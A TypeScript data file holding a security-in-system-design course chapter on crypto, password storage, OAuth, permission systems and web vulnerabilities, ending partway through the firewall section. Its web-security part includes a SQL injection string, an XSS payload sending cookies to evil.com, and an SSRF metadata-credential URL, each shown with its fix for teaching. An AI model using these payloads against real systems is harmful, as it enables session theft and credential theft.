import type { Chapter } from '../../types';

const chapter: Chapter = {
  slug: 'security',
  track: 'sd',
  order: 13,
  title: 'Security in system design',
  why: "Every design review asks 'how is this secured?'",
  level: 'Intermediate',
  duration: '1–2 weeks',
  tldr:
    'Security in design is about answering four questions for every component: **who is calling** (authentication), **what may they do** (authorisation), **who can read the data** (encryption, secrets, PII handling) and **what happens when someone attacks** (web vulnerabilities, DDoS, bots). Most of it is applying a small set of well-known building blocks correctly: TLS, password hashing, OAuth/OIDC, a permission model, parameterised queries, a WAF and a secrets vault.',
  analogy:
    'Think of an office building. The guard checks your badge at the door (authentication), your badge only opens certain floors (authorisation), sensitive files are in locked cabinets (encryption at rest), the master keys are in a safe that logs who opened it (KMS / vault), and the camera log records who went where (audit logging).',
  topics: [
    {
      title: 'Cryptography basics',
      subtopics: ['Symmetric vs asymmetric encryption', 'Encoding vs encryption vs hashing vs tokenization', 'Digital signatures', 'HTTPS / TLS handshake', 'Key management (KMS)'],
      blocks: [
        { type: 'p', text: '**Symmetric encryption** uses one shared secret key to both lock and unlock (AES). It is very fast, so it is used for bulk data, but both sides must somehow already have the key. **Asymmetric encryption** uses a key *pair*: a public key anyone may have and a private key only the owner keeps (RSA, elliptic curves). What one key locks, only the other unlocks. It solves the “how do we share a key with a stranger?” problem, but it is ~1000× slower. Real systems combine them: asymmetric to agree on a key, symmetric for the data.' },
        {
          type: 'table',
          head: ['Technique', 'Reversible?', 'Needs a key?', 'Purpose', 'Example'],
          rows: [
            ['Encoding', 'Yes, by anyone', 'No', 'Change format so data travels safely; **not security**', 'Base64, URL-encoding'],
            ['Encryption', 'Yes, with the key', 'Yes', 'Keep data secret', 'AES-GCM, RSA'],
            ['Hashing', 'No (one-way)', 'No', 'Fingerprint / integrity / password storage', 'SHA-256, bcrypt'],
            ['Tokenization', 'Only via the token vault', 'Vault lookup', 'Replace sensitive data with a meaningless stand-in', '`4242…4242` → `tok_8f3a`'],
          ],
        },
        { type: 'callout', tone: 'warn', text: 'Base64 is not encryption. A JWT payload is Base64, so anyone can read it; never put secrets in a JWT.' },
        { type: 'p', text: 'A **digital signature** proves *who* produced some data and that it was not changed. The signer hashes the data and encrypts the hash with their **private** key; anyone can verify with the **public** key. Signatures are behind TLS certificates, signed JWTs, signed software releases and Git commit signing.' },
        { type: 'code', lang: 'python', title: 'sign with the private key, verify with the public key', code: `
from cryptography.hazmat.primitives.asymmetric import ed25519

private = ed25519.Ed25519PrivateKey.generate()   # kept secret by the signer
public = private.public_key()                    # published to the world

msg = b"transfer 100 to bob"
sig = private.sign(msg)                          # only the private key can make this

public.verify(sig, msg)                          # ok: authentic and untouched
public.verify(sig, b"transfer 9999 to eve")      # raises InvalidSignature` },
        { type: 'p', text: '**HTTPS** is HTTP inside **TLS**. The TLS handshake does three jobs in one round trip (TLS 1.3): agree on a fresh symmetric key without ever sending it, prove the server really is `example.com` using its certificate, and then encrypt everything with fast symmetric crypto.' },
        {
          type: 'iso',
          scene: {
            title: 'The TLS 1.3 handshake',
            caption: 'Asymmetric crypto for identity and key agreement, symmetric crypto for the data.',
            nodes: [
              { id: 'br', kind: 'browser', x: 0, y: 2.4, label: 'Browser', desc: 'Has a built-in list of trusted root Certificate Authorities shipped with the OS/browser.' },
              { id: 'srv', kind: 'server', x: 5, y: 2.4, label: 'Server', sub: 'example.com', desc: 'Has a certificate (its public key + name, signed by a CA) and the matching private key, which never leaves the server (or its HSM).' },
              { id: 'ca', kind: 'lock', x: 1.6, y: -0.6, label: 'CA', sub: 'Let’s Encrypt', color: 'purple', desc: 'Certificate Authority. It signed the server’s certificate after checking the server controls the domain. Browsers trust its root key.' },
            ],
            edges: [{ from: 'br', to: 'srv' }, { from: 'ca', to: 'srv', dashed: true, label: 'signed cert' }, { from: 'br', to: 'ca', dashed: true }],
            steps: [
              { title: 'ClientHello', text: 'The browser sends supported cipher suites and a fresh **key share**: the public half of a one-time Diffie-Hellman key pair.', flows: [{ from: 'br', to: 'srv', label: 'ClientHello + key share' }], focus: ['br', 'srv'] },
              { title: 'ServerHello + certificate', text: 'The server replies with its own key share, its **certificate**, and a **signature** over the handshake made with its private key. That signature proves it owns the certificate.', flows: [{ from: 'srv', to: 'br', label: 'key share, cert, signature' }], focus: ['br', 'srv'] },
              { title: 'Verify identity', text: 'The browser checks the certificate chain up to a trusted root CA, checks the name matches `example.com` and the expiry date, then verifies the signature. A man-in-the-middle fails here.', focus: ['br', 'ca'], badges: [{ node: 'ca', text: 'chain trusted', tone: 'good' }, { node: 'br', text: 'name ✓ expiry ✓', tone: 'good' }] },
              { title: 'Same secret on both sides', text: 'Each side combines its own private key share with the other’s public share and gets the **same** symmetric key. The key itself never crossed the network.', focus: ['br', 'srv'], badges: [{ node: 'br', text: 'session key', tone: 'info' }, { node: 'srv', text: 'session key', tone: 'info' }] },
              { title: 'Encrypted traffic', text: 'Everything now flows encrypted with AES-GCM or ChaCha20 using that key: fast, and tamper-evident. Because the DH keys were one-time, stealing the server key later cannot decrypt today’s traffic (**forward secrecy**).', flows: [{ from: 'br', to: 'srv', label: 'GET /account (encrypted)', color: 'green' }, { from: 'srv', to: 'br', label: '200 (encrypted)', color: 'green' }] },
            ],
          },
        },
        { type: 'p', text: '**Key management (KMS)** is the hard part of crypto: AES is unbreakable, but a key in a config file is not. A **KMS** (AWS KMS, GCP KMS, HashiCorp Vault Transit) keeps master keys inside hardware security modules (HSMs) that never export them. Your app asks KMS to encrypt/decrypt small things (usually *data keys*), every use is checked against IAM and logged, and keys can be rotated centrally.' },
        { type: 'callout', tone: 'key', text: 'Never invent crypto. Use TLS for transport, a vetted library (libsodium, `cryptography`, Go `crypto`) for primitives, and a KMS for keys.' },
      ],
    },
    {
      title: 'Data protection',
      subtopics: ['Encryption in transit & at rest', 'Storing passwords safely (bcrypt, Argon2, salting)', 'Managing sensitive data / PII (masking, tokenization)', 'Data residency'],
      blocks: [
        { type: 'p', text: '**Encryption in transit** protects data moving over a network: TLS for public traffic *and* internal traffic (mTLS in a service mesh), because “inside the VPC” is not a security boundary. **Encryption at rest** protects data sitting on disks, backups and buckets if the storage is stolen or misconfigured. Cloud databases and buckets do this with one setting; for very sensitive fields, add **application-level** encryption so even a DB admin sees only ciphertext.' },
        { type: 'p', text: 'The standard way to encrypt lots of data with a KMS is **envelope encryption**: KMS gives you a fresh data key; you encrypt the data locally with it; you store the *encrypted* data key next to the data and throw the plaintext key away. To read, you ask KMS to unwrap the data key, which is checked and logged.' },
        {
          type: 'iso',
          scene: {
            title: 'Envelope encryption, tokenization and masking',
            nodes: [
              { id: 'app', kind: 'server', x: 0, y: 2, label: 'App', desc: 'The service handling customer data.' },
              { id: 'kms', kind: 'lock', x: 2.6, y: -0.4, label: 'KMS', sub: 'master key in HSM', color: 'purple', desc: 'Holds the master key (KEK) inside tamper-resistant hardware. It only ever encrypts/decrypts small data keys, under IAM policy, with an audit log.' },
              { id: 'db', kind: 'db', x: 5, y: 2.4, label: 'Customer DB', sub: 'encrypted at rest', desc: 'Stores ciphertext plus the wrapped data key. A stolen disk or snapshot is useless without KMS access.' },
              { id: 'tv', kind: 'lock', x: 2.6, y: 4.6, label: 'Token vault', sub: 'PCI zone', color: 'orange', desc: 'A small, heavily locked-down service that maps tokens to real card numbers. Only it is in PCI scope.' },
              { id: 'an', kind: 'monitor', x: 7.6, y: 4.6, label: 'Analytics', desc: 'Data warehouse and dashboards. Gets masked or tokenized data only.' },
            ],
            edges: [{ from: 'app', to: 'kms' }, { from: 'app', to: 'db' }, { from: 'app', to: 'tv' }, { from: 'db', to: 'an', dashed: true }],
            steps: [
              { title: 'Encrypted in transit', text: 'Every hop uses TLS, including app → database. Inside the network is not “safe”: assume someone can sniff it.', flows: [{ from: 'app', to: 'db', label: 'TLS' }], badges: [{ node: 'db', text: 'sslmode=verify-full', tone: 'good' }], focus: ['app', 'db'] },
              { title: 'Get a data key', text: 'The app calls `GenerateDataKey`. KMS returns the key twice: once in plaintext (use now) and once encrypted under the master key (store).', flows: [{ from: 'app', to: 'kms', label: 'GenerateDataKey' }, { from: 'kms', to: 'app', label: 'DEK + wrapped DEK' }], focus: ['app', 'kms'] },
              { title: 'Encrypt locally, forget the key', text: 'The app encrypts the record with the data key (AES-256-GCM), stores ciphertext + wrapped key, and wipes the plaintext key from memory.', flows: [{ from: 'app', to: 'db', label: 'ciphertext + wrapped DEK' }], badges: [{ node: 'db', text: 'at rest: encrypted', tone: 'good' }], focus: ['app', 'db'] },
              { title: 'Decrypt = ask KMS', text: 'To read, the app sends the wrapped key to KMS. KMS checks IAM, logs the call, and unwraps it. Revoke the app’s IAM permission and it can no longer read anything.', flows: [{ from: 'app', to: 'kms', label: 'Decrypt(wrapped)' }], badges: [{ node: 'kms', text: 'IAM ✓ · logged', tone: 'info' }], focus: ['app', 'kms'] },
              { title: 'Tokenize card numbers', text: 'The card number goes to the token vault and comes back as `tok_8f3a`. Everything else stores the token, so only the vault is in PCI scope.', flows: [{ from: 'app', to: 'tv', label: '4242 4242 …' }, { from: 'tv', to: 'app', label: 'tok_8f3a' }], focus: ['app', 'tv'] },
              { title: 'Mask for analytics', text: 'The warehouse gets `a***@gmail.com` and `**** 4242`: enough to count and group, useless to a thief.', flows: [{ from: 'db', to: 'an', label: 'masked export' }], badges: [{ node: 'an', text: 'no raw PII', tone: 'good' }], focus: ['db', 'an'] },
            ],
          },
        },
        { type: 'p', text: '**Storing passwords safely**: never store passwords, not even encrypted. Store a **slow, salted hash**. A **salt** is a random value unique per user, stored next to the hash, so two users with the password `hunter2` get different hashes and attackers cannot use precomputed “rainbow tables”. **Slow** matters because attackers who steal the DB will try billions of guesses: SHA-256 runs billions per second on a GPU, while **bcrypt** or **Argon2** (memory-hard, the modern recommendation) are tuned to take ~100 ms each, making brute force thousands of times more expensive.' },
        { type: 'code', lang: 'python', title: 'hashing and checking a password with Argon2', code: `
from argon2 import PasswordHasher
ph = PasswordHasher()                     # random salt + tuned time/memory cost built in

stored = ph.hash("hunter2")               # '$argon2id$v=19$m=65536,t=3,p=4$<salt>$<hash>'
# save 'stored' in the users table; the salt and settings live inside the string

ph.verify(stored, "hunter2")              # True (raises VerifyMismatchError on a wrong password)` },
        { type: 'p', text: '**Managing sensitive data / PII** (personally identifiable information: names, emails, phone numbers, IDs, card numbers) starts with *collecting less*. Then: classify fields, restrict who can query them, **mask** them in UIs, logs and analytics (show `****4242`), **tokenize** the most sensitive ones, keep them out of logs and error messages, and support deletion requests (GDPR “right to be forgotten”). A neat trick for deletion is *crypto-shredding*: encrypt each user’s data with their own key, then delete the key.' },
        { type: 'p', text: '**Data residency** means certain data must be stored (and sometimes processed) inside a given country or region: EU personal data under GDPR, health data, government or banking rules in India, China and elsewhere. In design terms that means region-pinned databases and buckets, routing users to their home region, keeping backups and logs in-region too, and being careful with global services (analytics, support tools, LLM APIs) that might copy data elsewhere.' },
        { type: 'callout', tone: 'sde', text: 'Grep your logs for emails, tokens and card numbers. Adding a log-scrubbing filter and removing `print(request.body)` is often the highest-value security fix in a codebase.' },
      ],
    },
    {
      title: 'Authentication',
      subtopics: ['Cookies vs sessions vs JWT vs PASETO', 'OAuth 2.0 flows & SSO', '2FA / TOTP (how Google Authenticator works)', 'Passkeys / WebAuthn', 'Password managers'],
      blocks: [
        { type: 'p', text: '**Authentication (AuthN)** proves who someone is. After login, the server needs a way to remember that on every later request. A **cookie** is just the browser’s transport: a small value the browser automatically sends back. What you put in it is the real choice: a **session ID** (random string pointing to server-side session data in Redis/DB) or a self-contained **token** like a JWT.' },
        {
          type: 'table',
          head: ['Approach', 'Where state lives', 'Revocation', 'Good for', 'Watch out'],
          rows: [
            ['Server session + cookie', 'Server (Redis/DB)', 'Instant: delete the session', 'Classic web apps', 'Needs a shared session store'],
            ['JWT', 'Inside the signed token', 'Hard: valid until it expires', 'APIs, service-to-service, mobile', 'Keep short-lived (5–15 min) + refresh tokens; `alg` confusion bugs'],
            ['PASETO', 'Inside the token', 'Same as JWT', 'Same as JWT, safer defaults', 'Less ecosystem support'],
          ],
        },
        { type: 'p', text: 'A **JWT** is `header.payload.signature`, Base64-encoded: readable by anyone, but tamper-proof because of the signature. Servers can verify it without a database lookup, which is why APIs love it. **PASETO** is a JWT alternative that removes the footguns: no algorithm choice in the header (a JWT library that trusts `alg: none` is a classic vulnerability), only modern, versioned crypto.' },
        { type: 'code', lang: 'http', title: 'session cookie vs bearer token', code: `
# Session: opaque random id; server looks it up
Set-Cookie: sid=8f3a9c...; HttpOnly; Secure; SameSite=Lax; Path=/

# JWT: self-contained, verified by signature
Authorization: Bearer eyJhbGciOiJFUzI1NiJ9.eyJzdWIiOiI0MiIsImV4cCI6MTcwMH0.MEUCIQ...` },
        { type: 'p', text: '**OAuth 2.0** is a protocol for *delegated authorization*: letting an app act on your behalf without giving it your password. **OpenID Connect (OIDC)** adds an ID token on top so it can also be used for login. **SSO (single sign-on)** means one identity provider (Okta, Google, Azure AD) logs you into many apps: you log in once, and every app trusts the IdP. The main flows: **authorization code + PKCE** (web and mobile apps with a user), **client credentials** (service-to-service, no user), and **device code** (TVs and CLIs). The old *implicit* flow is deprecated.' },
        {
          type: 'iso',
          scene: {
            title: 'OAuth 2.0 authorization code flow + SSO',
            caption: 'The app never sees the password; tokens are exchanged on a back channel.',
            nodes: [
              { id: 'br', kind: 'browser', x: 0, y: 2.4, label: 'Browser', desc: 'The user’s browser, bouncing between the app and the identity provider via redirects.' },
              { id: 'cl', kind: 'server', x: 2.6, y: 0.2, label: 'App backend', sub: 'OAuth client', color: 'blue', desc: 'Your app. Registered at the IdP with a client id and redirect URL.' },
              { id: 'idp', kind: 'lock', x: 2.6, y: 4.8, label: 'Identity provider', sub: 'Okta / Google', color: 'purple', desc: 'Checks the password and second factor, keeps an SSO session cookie, and issues tokens.' },
              { id: 'api', kind: 'server', x: 6.4, y: 1.6, label: 'Resource API', desc: 'An API that accepts access tokens and verifies their signature using the IdP’s public keys (JWKS).' },
              { id: 'app2', kind: 'server', x: 5.6, y: 4.2, label: 'Wiki app', color: 'teal', appear: 5, desc: 'A second app using the same IdP. This is where SSO shows its value.' },
            ],
            edges: [{ from: 'br', to: 'cl' }, { from: 'br', to: 'idp' }, { from: 'cl', to: 'idp', dashed: true, label: 'back channel' }, { from: 'cl', to: 'api' }, { from: 'idp', to: 'app2', dashed: true }],
            steps: [
              { title: 'Redirect to the IdP', text: 'User clicks “Log in”. The app redirects the browser to the IdP’s `/authorize` with `client_id`, `redirect_uri`, `scope`, a random `state`, and a PKCE `code_challenge`.', flows: [{ from: 'cl', to: 'br', label: '302 /authorize' }, { from: 'br', to: 'idp', label: 'GET /authorize' }], focus: ['br', 'cl', 'idp'] },
              { title: 'User logs in at the IdP', text: 'The password and 2FA are typed on the IdP’s page, never on the app. The IdP also sets its own SSO session cookie.', focus: ['br', 'idp'], badges: [{ node: 'idp', text: 'password + 2FA', tone: 'good' }] },
              { title: 'Authorization code', text: 'The IdP redirects back to the app with a short-lived, single-use `code`. It is useless on its own, so it is fine that it passed through the browser.', flows: [{ from: 'idp', to: 'br', label: '302 ?code=abc' }, { from: 'br', to: 'cl', label: 'code=abc' }], focus: ['br', 'cl', 'idp'] },
              { title: 'Exchange code for tokens', text: 'Server-to-server, the app sends the code plus its client secret / PKCE `code_verifier` and receives an **access token**, an **ID token** (who the user is) and a **refresh token**.', flows: [{ from: 'cl', to: 'idp', label: 'POST /token' }, { from: 'idp', to: 'cl', label: 'access + id + refresh' }], focus: ['cl', 'idp'] },
              { title: 'Call the API', text: 'The app sends `Authorization: Bearer <access token>`. The API verifies the signature and expiry locally and reads the scopes; no call to the IdP needed.', flows: [{ from: 'cl', to: 'api', label: 'Bearer token' }], badges: [{ node: 'api', text: 'sig ✓ scope ✓', tone: 'good' }], focus: ['cl', 'api'] },
              { title: 'Single sign-on', text: 'Later the user opens the Wiki. It redirects to the same IdP, which sees its SSO cookie and immediately returns a code: no password prompt. Disable the user at the IdP and every app loses access.', flows: [{ from: 'br', to: 'idp', label: 'SSO cookie' }, { from: 'idp', to: 'app2', label: 'code → tokens' }], badges: [{ node: 'app2', text: 'no login prompt', tone: 'good' }], focus: ['br', 'idp', 'app2'] },
            ],
          },
        },
        { type: 'p', text: '**2FA / TOTP** adds a second factor: something you *have*. When you scan the QR code, the site and Google Authenticator share a secret. Every 30 seconds both compute `HMAC(secret, current_time / 30)` and turn it into 6 digits. No network needed: the phone and server just agree because they share the secret and the clock.' },
        { type: 'code', lang: 'python', title: 'TOTP in a few lines (RFC 6238)', code: `
import hmac, hashlib, struct, time

def totp(secret: bytes, step=30, digits=6):
    counter = int(time.time() // step)                       # same on phone and server
    h = hmac.new(secret, struct.pack(">Q", counter), hashlib.sha1).digest()
    o = h[-1] & 0x0F                                         # dynamic truncation
    code = (struct.unpack(">I", h[o:o + 4])[0] & 0x7FFFFFFF) % 10 ** digits
    return f"{code:0{digits}d}"                              # e.g. '492039'` },
        { type: 'p', text: '**Passkeys / WebAuthn** replace passwords with a key pair. On sign-up, your device creates a key pair for that exact website; the site stores only the **public** key. On login, the site sends a random challenge, your device signs it with the private key after a fingerprint/face/PIN check, and the site verifies the signature. There is no shared secret to steal from the server, and because the key is bound to the real domain, a phishing site cannot use it. Passkeys sync across your devices via iCloud Keychain / Google Password Manager.' },
        { type: 'p', text: '**Password managers** (1Password, Bitwarden, the browser’s built-in one) generate a unique random password per site and fill it in, which defeats credential stuffing (reusing leaked passwords elsewhere). They also refuse to autofill on look-alike domains, a quiet anti-phishing feature. For system designers the lesson is: support long passwords and paste, add autocomplete attributes, and offer passkeys.' },
        { type: 'callout', tone: 'tip', text: 'Do not build login yourself if you can avoid it. An IdP (Auth0, Cognito, Keycloak, Okta) gives you OIDC, 2FA, passkeys, brute-force protection and SSO, and you focus on authorisation.' },
      ],
    },
    {
      title: 'Authorisation',
      subtopics: ['AuthN vs AuthZ', 'RBAC / ABAC / ReBAC', 'Designing a permission system', 'Least privilege', 'Zero trust', 'Audit logging'],
      blocks: [
        { type: 'p', text: '**AuthN vs AuthZ**: authentication answers “who are you?”; authorisation answers “are you allowed to do *this* to *that*?”. They are separate steps, and the second one happens on every request, for every resource. Most real-world breaches in APIs are authorisation bugs: user 42 changes the URL to `/invoices/43` and the server never checks ownership (OWASP’s #1, “Broken Access Control”).' },
        {
          type: 'table',
          head: ['Model', 'Decision based on', 'Example rule', 'Good for'],
          rows: [
            ['RBAC (role-based)', 'User’s roles', '`editor` can edit any article', 'Admin panels, internal tools'],
            ['ABAC (attribute-based)', 'Attributes of user, resource, environment', 'Doctor can read records of patients in *their* ward, during *shift hours*', 'Fine-grained, policy-heavy domains'],
            ['ReBAC (relationship-based)', 'Graph of relationships', 'You can edit a doc if you are editor of its folder, or member of a team that is', 'Google Drive-style sharing, multi-tenant SaaS'],
          ],
        },
        { type: 'p', text: '**Designing a permission system** comes down to a single question your code asks everywhere: `check(subject, action, resource)`. Centralise that check in one place (a library or a policy service such as OPA, Cedar, SpiceDB, OpenFGA based on Google’s Zanzibar), store relationships or roles as data, default to **deny**, and make it fast (cache, colocate) because it runs on every request.' },
        {
          type: 'iso',
          scene: {
            title: 'A permission check, step by step',
            nodes: [
              { id: 'u', kind: 'user', x: 0, y: 2, label: 'Alice', desc: 'Engineer in the `eng` team.' },
              { id: 'gw', kind: 'gateway', x: 2.4, y: 2, label: 'API gateway', sub: 'AuthN: verify JWT', desc: 'Verifies the token signature and expiry. Now we know *who* it is, but not what she may do.' },
              { id: 'svc', kind: 'server', x: 5, y: 2, label: 'Docs service', desc: 'Owns documents. Before any read or write it asks the policy engine.' },
              { id: 'pdp', kind: 'lock', x: 5, y: 4.6, label: 'Policy engine', sub: 'SpiceDB / OPA', color: 'purple', desc: 'Stores relationships like `doc:42#parent@folder:eng` and `folder:eng#editor@team:eng#member` and answers check() calls in milliseconds.' },
              { id: 'aud', kind: 'doc', x: 7.6, y: 2, label: 'Audit log', sub: 'append-only', color: 'slate', desc: 'Immutable record: who, did what, to which resource, when, from where, allowed or denied.' },
            ],
            edges: [{ from: 'u', to: 'gw' }, { from: 'gw', to: 'svc' }, { from: 'svc', to: 'pdp' }, { from: 'svc', to: 'aud' }],
            steps: [
              { title: 'AuthN first', text: 'Alice sends `PUT /docs/42` with her token. The gateway verifies it: `sub=alice`. That is identity, not permission.', flows: [{ from: 'u', to: 'gw', label: 'PUT /docs/42' }, { from: 'gw', to: 'svc', label: 'user=alice' }], badges: [{ node: 'gw', text: 'who: alice', tone: 'good' }] },
              { title: 'Ask one question', text: 'The service does not hard-code rules. It asks `check(user:alice, edit, doc:42)`.', flows: [{ from: 'svc', to: 'pdp', label: 'check(alice, edit, doc:42)' }], focus: ['svc', 'pdp'] },
              { title: 'Walk the relationships (ReBAC)', text: 'doc:42 is in folder:eng → team:eng are editors of folder:eng → alice is a member of team:eng. Path found, so **allow**.', flows: [{ from: 'pdp', to: 'svc', label: 'ALLOW', color: 'green' }], badges: [{ node: 'pdp', text: 'alice → team → folder → doc', tone: 'good' }], focus: ['svc', 'pdp'] },
              { title: 'Least privilege says no', text: 'Alice then tries `DELETE /docs/42`. Only owners may delete, and no path grants her that. Default deny → `403`.', flows: [{ from: 'svc', to: 'pdp', label: 'check(alice, delete, doc:42)' }, { from: 'pdp', to: 'svc', label: 'DENY', color: 'red' }, { from: 'svc', to: 'u', label: '403', color: 'red' }], badges: [{ node: 'pdp', text: 'deny', tone: 'bad' }] },
              { title: 'Audit everything', text: 'Both decisions are written to an append-only audit log, shipped to a store engineers cannot edit. When something goes wrong, you can answer “who did this?”.', flows: [{ from: 'svc', to: 'aud', label: 'alice edit doc:42 ALLOW' }, { from: 'svc', to: 'aud', label: 'alice delete DENY' }], focus: ['svc', 'aud'] },
              { title: 'Zero trust inside too', text: 'Every internal hop also authenticates (mTLS + token) and re-checks permissions. Being “inside the network” grants nothing.', focus: ['gw', 'svc', 'pdp'], badges: [{ node: 'svc', text: 'verify every call', tone: 'info' }] },
            ],
          },
        },
        { type: 'code', lang: 'typescript', title: 'one check, enforced in one place', code: `
async function updateDoc(user: User, docId: string, body: DocPatch) {
  // the ONLY place the rule lives; default deny if the check fails or errors
  if (!(await authz.check(\`user:\${user.id}\`, 'edit', \`doc:\${docId}\`))) {
    audit.log({ user: user.id, action: 'edit', resource: docId, decision: 'deny' });
    throw new ForbiddenError();
  }
  audit.log({ user: user.id, action: 'edit', resource: docId, decision: 'allow' });
  return docs.update(docId, body);
}` },
        { type: 'p', text: '**Least privilege**: every user, service and CI job gets only the permissions it needs, for only as long as it needs them. In practice: one IAM role per service with narrow policies, read-only DB users for read paths, no long-lived admin credentials (use just-in-time access with approval), and scoped OAuth tokens.' },
        { type: 'p', text: '**Zero trust** throws away the “castle and moat” idea where anything inside the corporate network is trusted. Instead: authenticate and authorise every request based on identity (user + device + service), encrypt everything, and grant access per application rather than per network. Google’s BeyondCorp is the famous example; service meshes with mTLS bring it to service-to-service traffic.' },
        { type: 'p', text: '**Audit logging** records security-relevant events (logins, permission changes, data exports, admin actions, denied requests) with who, what, when, where and outcome. Make it append-only and tamper-evident, ship it off the box quickly, keep it as long as compliance requires, and alert on suspicious patterns.' },
      ],
    },
    {
      title: 'Web security',
      subtopics: ['OWASP Top 10', 'SQL injection', 'XSS', 'CSRF', 'CORS', 'SSRF'],
      blocks: [
        { type: 'p', text: 'The **OWASP Top 10** is the industry’s list of the most common web application risks, updated every few years. The 2021 list: **Broken Access Control**, Cryptographic Failures, **Injection** (SQL, XSS), Insecure Design, Security Misconfiguration, Vulnerable & Outdated Components, Identification & Authentication Failures, Software & Data Integrity Failures, Security Logging & Monitoring Failures, and **SSRF**. It is the checklist reviewers and pen-testers use, so know it by heart.' },
        { type: 'p', text: '**SQL injection** happens when user input is pasted into a SQL string, so the input can change the query itself. The fix is always the same: **parameterised queries** (placeholders), where the database treats input strictly as data.' },
        { type: 'code', lang: 'python', title: 'SQL injection and the fix', code: `
email = "x' OR '1'='1"                                   # attacker input

# VULNERABLE: input becomes part of the SQL -> returns every user
db.execute(f"SELECT * FROM users WHERE email = '{email}'")

# SAFE: placeholder; the driver sends the value separately from the query
db.execute("SELECT * FROM users WHERE email = %s", (email,))` },
        { type: 'p', text: '**XSS (cross-site scripting)** is injection into HTML: an attacker gets their JavaScript to run on *your* page in another user’s browser, where it can steal data or act as them. It happens when user content (a comment, a username) is rendered without escaping. Fixes: frameworks that escape by default (React escapes `{text}`; beware `dangerouslySetInnerHTML`), sanitise any HTML you must allow, a **Content-Security-Policy** header to block inline scripts, and `HttpOnly` cookies so scripts cannot read session cookies.' },
        { type: 'code', lang: 'typescript', title: 'XSS: escaped vs raw', code: `
const comment = '<img src=x onerror="fetch(\\'//evil.com?c=\\'+document.cookie)">';

<p>{comment}</p>                                         // SAFE: React renders it as text
<p dangerouslySetInnerHTML={{ __html: comment }} />      // XSS: the browser runs it` },
        { type: 'p', text: '**CSRF (cross-site request forgery)**: you are logged into your bank; a malicious page you visit submits a hidden form to `bank.com/transfer`. The browser helpfully attaches your bank cookie, so the request looks legitimate. Fixes: `SameSite=Lax` or `Strict` cookies (the modern default stops most CSRF), anti-CSRF tokens in forms, and checking the `Origin` header. APIs using `Authorization: Bearer` headers instead of cookies are not exposed, since browsers never add that header automatically.' },
        { type: 'p', text: '**CORS (cross-origin resource sharing)** is not an attack but a browser safety rule that confuses everyone. By default, JavaScript on `app.com` cannot read responses from `api.other.com` (the **same-origin policy**). CORS headers are how the API *opts in*: `Access-Control-Allow-Origin: https://app.com`. CORS protects users’ browsers, not your server: curl ignores it. Never reflect any origin with credentials allowed, and never use `*` for authenticated APIs.' },
        { type: 'p', text: '**SSRF (server-side request forgery)**: your server fetches a URL supplied by the user (link previews, webhooks, image import). The attacker supplies an *internal* URL, and your server, which sits inside the network, fetches it for them. The classic target is the cloud metadata endpoint, which hands out credentials.' },
        {
          type: 'iso',
          scene: {
            title: 'SSRF: turning your server into the attacker’s proxy',
            nodes: [
              { id: 'att', kind: 'user', x: 0, y: 2, label: 'Attacker', color: 'red', desc: 'An ordinary user of your “preview a link” feature, with bad intentions.' },
              { id: 'ext', kind: 'cloud', x: 0, y: -0.6, label: 'Public site', desc: 'Where the feature is supposed to fetch from: news articles, images.' },
              { id: 'app', kind: 'server', x: 2.6, y: 2, label: 'Image fetcher', sub: '/preview?url=', desc: 'Fetches whatever URL it is given and returns the result. It runs inside your VPC with an IAM role.' },
              { id: 'meta', kind: 'lock', x: 5.6, y: -0.4, label: 'Metadata API', sub: '169.254.169.254', color: 'orange', desc: 'The cloud instance metadata service. Reachable only from inside the instance, and it hands out the instance’s temporary IAM credentials.' },
              { id: 'adm', kind: 'server', x: 6.4, y: 3, label: 'Internal admin', sub: 'no auth inside VPC', color: 'slate', desc: 'An internal tool that assumed “only trusted machines can reach me”.' },
            ],
            zones: [{ id: 'vpc', x: 1.6, y: -0.8, w: 6, d: 5, label: 'Your VPC', color: 'indigo' }],
            edges: [{ from: 'att', to: 'app' }, { from: 'app', to: 'ext' }, { from: 'app', to: 'meta', dashed: true }, { from: 'app', to: 'adm', dashed: true }],
            steps: [
              { title: 'The intended feature', text: 'A user pastes a link; the server fetches it to build a preview card. Seems harmless.', flows: [{ from: 'att', to: 'app', label: 'url=https://news.com/a' }, { from: 'app', to: 'ext', label: 'GET' }], focus: ['att', 'app', 'ext'] },
              { title: 'Point it inward', text: 'The attacker sends `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/app-role`. The server is inside the VPC, so the request works.', flows: [{ from: 'att', to: 'app', label: 'url=169.254.169.254/…', color: 'red' }, { from: 'app', to: 'meta', label: 'GET', color: 'red' }], focus: ['att', 'app', 'meta'] },
              { title: 'Credentials leak', text: 'The metadata service returns the instance’s IAM keys, and the app dutifully shows them as the “preview”. This is how the 2019 Capital One breach happened.', flows: [{ from: 'meta', to: 'app', label: 'AccessKeyId…', color: 'red' }, { from: 'app', to: 'att', label: 'AWS keys', color: 'red' }], badges: [{ node: 'att', text: 'has your IAM keys', tone: 'bad' }] },
              { title: 'Other internal targets', text: 'The same trick reaches internal admin panels, databases with HTTP APIs, and anything else that trusts network location.', flows: [{ from: 'app', to: 'adm', label: 'GET /admin/users', color: 'red' }], badges: [{ node: 'adm', text: 'exposed', tone: 'bad' }], focus: ['app', 'adm'] },
              { title: 'The fix', text: 'Allow-list schemes and hosts; resolve DNS and **block private, loopback and link-local IPs** (re-check after redirects); send fetches through an egress proxy; require IMDSv2 (session token header); and give internal services real auth.', flows: [{ from: 'att', to: 'app', label: 'url=169.254…' }, { from: 'app', to: 'att', label: '400 blocked', color: 'green' }], badges: [{ node: 'app', text: 'private IP → deny', tone: 'good' }, { node: 'meta', text: 'IMDSv2 only', tone: 'good' }] },
            ],
          },
        },
        { type: 'callout', tone: 'key', text: 'Nearly every web vulnerability is “data treated as code” (SQLi, XSS) or “trust based on where a request comes from” (CSRF, SSRF). Keep data as data, and authenticate every request.' },
      ],
    },
    {
      title: 'Network & edge protection',
      subtopics: ['Firewalls & their use cases', 'VPNs', 'DDoS mitigation', 'WAF', 'Bot protection'],
      blocks: [
        { type: 'p', text: 'The edge is where the internet meets your system, so it is where you stop the bulk of bad traffic cheaply, before it costs you CPU. Defence comes in layers: big, dumb, fast filters at the front, and smarter, more expensive checks behind them.' },
        { type: 'p', text: '**Firewalls** allow or deny traffic by rules. A *network firewall* (cloud security groups, network ACLs, iptables) works on IPs, ports and protocols: “the DB accepts 5432 only from the app subnet”. A *next-gen firewall* inspects application protocols. Use cases: shrink the attack surface (only 443 public), segment tiers (web ↔ app ↔ DB), restrict egress (servers may only call known destinations), and isolate tenants or environments.' },
